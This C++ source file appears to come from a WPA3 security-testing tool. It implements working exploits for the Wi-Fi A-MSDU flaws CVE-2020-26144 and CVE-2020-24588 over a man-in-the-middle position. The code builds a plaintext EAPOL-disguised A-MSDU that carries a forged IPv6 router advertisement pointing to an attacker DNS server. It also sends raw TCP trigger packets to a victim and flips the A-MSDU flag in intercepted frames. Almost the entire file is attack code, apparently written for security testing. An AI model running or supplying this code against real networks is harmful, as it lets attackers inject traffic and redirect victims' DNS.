#include "attacks/mc_mitm/amsdu/amsdu.h"
#include "net_parser/dot11/amsdu.h"
#include "net_parser/dot11/ccmp_defs.h"
#include "net_parser/dot11/common.h"
#include "net_parser/dot11/data.h"
#include "net_parser/icmpv6_defs.h"
#include "net_parser/ipv4_defs.h"
#include "net_parser/ipv6_defs.h"
#include "net_parser/llc_snap_defs.h"
#include "net_parser/radiotap_defs.h"
#include "net_parser/tcp_defs.h"
#include <arpa/inet.h>
#include <array>
#include <cerrno>
#include <cstring>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <stdexcept>
#include <string>
#include <string_view>
#include <sys/socket.h>
#include <sys/wait.h>
#include <unistd.h>
#include "attacks/mc_mitm/mc_mitm_hooks.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/log.h"
namespace wpa3_tester::amsdu {
using namespace std;

namespace {
constexpr string_view DEFAULT_AP_IP = "172.16.100.1";
constexpr uint16_t TRIGGER_IP_ID = 34; // A-MSDU subframe-1 length field = IP.id
constexpr uint16_t TRIGGER_SRC_PORT = 12345;
constexpr uint16_t TRIGGER_DST_PORT = 80;
constexpr array<uint8_t, sizeof(uint32_t)> SF1_MINIMAL_DATA = {0, 0, 0, 0};

// Hooks: fire CVE-2020-26144 injection once the MitM is live
class AmsduHooks : public McMitmHooks {
    AmsduAttack *attack_;
public:
    explicit AmsduHooks(AmsduAttack *a) : attack_(a) {}
    void on_client_connected(McMitm &) override {
        attack_->schedule_hooks();
    }
};
}
void AmsduAttack::schedule_hooks() {
    if(hook_delay_ms <= 0) {
        fire_hooks();
        return;
    }
    hooks_deadline_ = std::chrono::steady_clock::now() + std::chrono::milliseconds(hook_delay_ms);
    hooks_pending_ = true;
    log(LogLevel::INFO, "A-MSDU hooks scheduled in {} ms", hook_delay_ms);
}
void AmsduAttack::process_pending_hooks() {
    if(!hooks_pending_) return;
    if(std::chrono::steady_clock::now() < hooks_deadline_) return;
    hooks_pending_ = false;
    fire_hooks();
}
void AmsduAttack::fire_hooks() {
    inject_amsdu_26144();
    send_trigger_24588();
}
void AmsduAttack::run(RunStatus &rs, int timeout_sec) {
    if(!victim_ip.empty() && watch_inner_size == 0)
        watch_inner_size = compute_watch_inner_size();
    set_hooks(make_unique<AmsduHooks>(this));
    McMitm::run(rs, timeout_sec);
}
// CVE-2020-24588 - detect trigger frame, flip A-MSDU bit
bool AmsduAttack::is_trigger_frame(const frame_raw_t &raw) const {
    if(watch_inner_size == 0 || cve24588_flipped_) return false;
    if(client_state.get_state() < ClientState::GotMitm) return false;
    const uint16_t rt_len = radiotap::get_rt_len(raw);
    if(!rt_len) return false;
    if(raw.size() < rt_len + dot11::QOS_DATA_HDR_SIZE) return false;
    const size_t inner = raw.size() - rt_len;
    if(inner != watch_inner_size && inner != watch_inner_size + dot11::FCS_SIZE) return false;
    const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
    if(hdr->type()    != dot11::TYPE_DATA)  return false;
    if(hdr->subtype() != dot11::QOS_DATA)   return false;
    if(!hdr->is_set(dot11::FC1_FROM_DS))    return false;
    if(hdr->is_set(dot11::FC1_TO_DS))       return false;
    return true;
}
void AmsduAttack::flip_amsdu_bit(frame_raw_t &raw) {
    const uint16_t rt_len = radiotap::get_rt_len(raw);
    if(!rt_len) return;
    const size_t qos_off = rt_len + sizeof(dot11::MgmtHdr);
    if(raw.size() <= qos_off) return;
    raw[qos_off] |= dot11::QOS_AMSDU_PRESENT;
}
void AmsduAttack::handle_rx_real_chan(const frame_raw_t &raw) {
    process_pending_hooks();
    if(is_trigger_frame(raw)) {
        log(LogLevel::INFO, "A-MSDU CVE-2020-24588: trigger frame (inner={}B), flipping A-MSDU bit", watch_inner_size);
        frame_raw_t modified = raw;
        flip_amsdu_bit(modified);
        send_to_rogue(modified);
        cve24588_flipped_ = true;
        return;
    }
    McMitm::handle_rx_real_chan(raw);
}
void AmsduAttack::handle_rx_rogue_chan(const frame_raw_t &raw) {
    process_pending_hooks();
    McMitm::handle_rx_rogue_chan(raw);
}
vector<uint8_t> AmsduAttack::build_amsdu_payload() const {
    // ---- subframe 2: ICMPv6 RA broadcast (last subframe) ----
    const ipv6::Address src_v6 = ipv6::parse_address("fe80::1");
    const ipv6::Address dst_v6 = ipv6::parse_address("ff02::1");
    const ipv6::Address dns_v6 = ipv6::parse_address(attacker_dns_v6);
    const auto icmpv6 = icmpv6::make_router_advertisement(src_v6, dst_v6, dns_v6);
    const auto ipv6_packet = ipv6::make_packet(
        src_v6, dst_v6, ipv6::NEXT_HEADER_ICMPV6, icmpv6, icmpv6::RA_IPV6_HOP_LIMIT);
    const auto llc_ipv6 = llc_snap::to_bytes(llc_snap::HDR_IPV6);
    vector<uint8_t> sf2_data;
    sf2_data.reserve(sizeof(llc_snap::Header) + ipv6_packet.size());
    sf2_data.insert(sf2_data.end(), llc_ipv6.begin(), llc_ipv6.end());
    sf2_data.insert(sf2_data.end(), ipv6_packet.begin(), ipv6_packet.end());
    const MacAddr bcast = MacAddr::broadcast();
    const MacAddr ap_mac = ap.get(SK::mac);
    auto sf2 = dot11::make_amsdu_subframe(bcast, ap_mac, sf2_data, true);
    // ---- subframe 1: EAPOL-looking (first 8 bytes = AA AA 03 00 00 00 88 8E) ----
    // dest MAC bytes 0-5 = AA:AA:03:00:00:00 (first 6 bytes of LLC/SNAP EAPOL)
    // src MAC bytes 0-1 = 88:8E               (last 2 bytes of LLC/SNAP EAPOL EtherType)
    const auto llc_eapol = llc_snap::to_bytes(llc_snap::HDR_EAPOL);
    array<uint8_t, MacAddr::len> sf1_dst_bytes{};
    for(size_t i = 0; i < MacAddr::len; ++i) sf1_dst_bytes[i] = llc_eapol[i];
    const MacAddr sf1_dst(sf1_dst_bytes.data());
    array<uint8_t, MacAddr::len> sf1_src_bytes{};
    sf1_src_bytes[0] = llc_snap::HDR_EAPOL.snap.ethertype[0];
    sf1_src_bytes[1] = llc_snap::HDR_EAPOL.snap.ethertype[1];
    const MacAddr sf1_src(sf1_src_bytes.data());
    auto sf1 = dot11::make_amsdu_subframe(sf1_dst, sf1_src, SF1_MINIMAL_DATA, false);
    vector<uint8_t> payload;
    payload.insert(payload.end(), sf1.begin(), sf1.end());
    payload.insert(payload.end(), sf2.begin(), sf2.end());
    return payload;
}
void AmsduAttack::inject_amsdu_26144() {
    if(!inject_eapol_amsdu || cve26144_injected_) return;
    cve26144_injected_ = true;
    log(LogLevel::INFO, "A-MSDU CVE-2020-26144: injecting plaintext EAPOL A-MSDU -> real AP (dns={})", attacker_dns_v6);
    const MacAddr ap_mac = ap.get(SK::mac);
    const MacAddr client_mac = client_state.get_mac();
    const auto payload = build_amsdu_payload();
    const auto frame = dot11::make_qos_data_frame(
        ap_mac, client_mac, ap_mac, 0, dot11::QOS_AMSDU_PRESENT,
        /*to_ds=*/true, /*from_ds=*/false, false, payload);
    send_to_real(ensure_radiotap(frame));
}
size_t AmsduAttack::compute_watch_inner_size() const {
    const auto payload = build_amsdu_payload();
    const size_t sf1_size = dot11::amsdu_subframe_size(SF1_MINIMAL_DATA.size(), false);
    const size_t sf2_size = payload.size() - sf1_size;
    // inner = MAC_hdr(24)+QoS(2)+CCMP_hdr(8)+LLC/SNAP(8)+IP_hdr(20)+TCP_hdr(20)+sf2+CCMP_MIC(8)
    return dot11::QOS_DATA_HDR_SIZE + sizeof(dot11::CcmpHeader) + sizeof(llc_snap::Header)
        + sizeof(ipv4::Header) + sizeof(tcp::Header) + sf2_size + sizeof(dot11::CcmpMic);
}
void AmsduAttack::send_trigger_24588() {
    if(victim_ip.empty() || cve24588_flipped_) return;
    log(LogLevel::INFO, "A-MSDU CVE-2020-24588: sending {} trigger packets to {}", trigger_count, victim_ip);
    // TCP payload = sf2 (bytes [sf1_size..] of full A-MSDU payload)
    const auto full = build_amsdu_payload();
    const size_t sf1_size = dot11::amsdu_subframe_size(SF1_MINIMAL_DATA.size(), false);
    const vector sf2(full.begin() + static_cast<ptrdiff_t>(sf1_size), full.end());
    ipv4::Address dst_addr{};
    try {
        dst_addr = ipv4::parse_address(victim_ip);
    } catch(const std::invalid_argument &) {
        log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: invalid victim_ip '{}'", victim_ip);
        return;
    }
    struct sockaddr_in dst{};
    dst.sin_family = AF_INET;
    memcpy(&dst.sin_addr, dst_addr.data(), dst_addr.size());
    // Trigger must originate on the AP's side of the link, otherwise it never
    // traverses the real AP (root netns has no route to the client subnet).
    const string src_ip = ap[SK::ip_addr].value_or(string(DEFAULT_AP_IP));
    ipv4::Address src_addr{};
    try {
        src_addr = ipv4::parse_address(src_ip);
    } catch(const std::invalid_argument &) {
        log(LogLevel::WARNING, "A-MSDU CVE-2020-24588: invalid AP ip_addr '{}', using {}", src_ip, DEFAULT_AP_IP);
        src_addr = ipv4::parse_address(DEFAULT_AP_IP);
    }
    const tcp::SegmentFields tcp_fields{
        .src_port = TRIGGER_SRC_PORT,
        .dst_port = TRIGGER_DST_PORT,
        .seq_num = 0,
        .ack_num = 0,
        .flags = tcp::FLAG_SYN,
        .window = tcp::WINDOW_MAX,
        .urgent_ptr = 0,
    };
    const auto tcp_segment = tcp::make_segment(src_addr, dst_addr, tcp_fields, sf2);
    const auto pkt = ipv4::make_packet(
        src_addr, dst_addr, ipv4::PROTO_TCP, TRIGGER_IP_ID, tcp_segment);
    // Send from inside the AP's network namespace so the packet is routed
    // through the real AP and encrypted towards the victim.
    const std::string ap_netns = ap[SK::netns].value_or("");
    int nfd = -1;
    if(!ap_netns.empty()) {
        nfd = open(("/var/run/netns/" + ap_netns).c_str(), O_RDONLY | O_CLOEXEC);
        if(nfd < 0)
            log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: cannot open netns '{}': {}", ap_netns, strerror(errno));
    }
    const pid_t pid = fork();
    if(pid == 0) {
        if(nfd >= 0 && setns(nfd, CLONE_NEWNET) != 0) _exit(10);
        const int fd = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        if(fd < 0) _exit(11);
        constexpr int on = 1;
        setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &on, sizeof(on));
        int sent = 0;
        for(int i = 0; i < trigger_count; ++i) {
            if(sendto(fd, pkt.data(), pkt.size(), 0,
                   reinterpret_cast<const sockaddr *>(&dst), sizeof(dst)) >= 0)
                sent++;
        }
        close(fd);
        _exit(sent == trigger_count ? 0 : 12);
    }
    if(nfd >= 0) close(nfd);
    if(pid < 0) {
        log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: fork failed: {}", strerror(errno));
        return;
    }
    int status = 0;
    waitpid(pid, &status, 0);
    if(!WIFEXITED(status) || WEXITSTATUS(status) != 0)
        log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: trigger send failed in netns '{}' (status={})",
            ap_netns, WIFEXITED(status) ? WEXITSTATUS(status) : -1);
    else
        log(LogLevel::INFO, "A-MSDU CVE-2020-24588: sent {} trigger packets src={} netns={}",
            trigger_count, src_ip, ap_netns.empty() ? "root" : ap_netns);
}
}
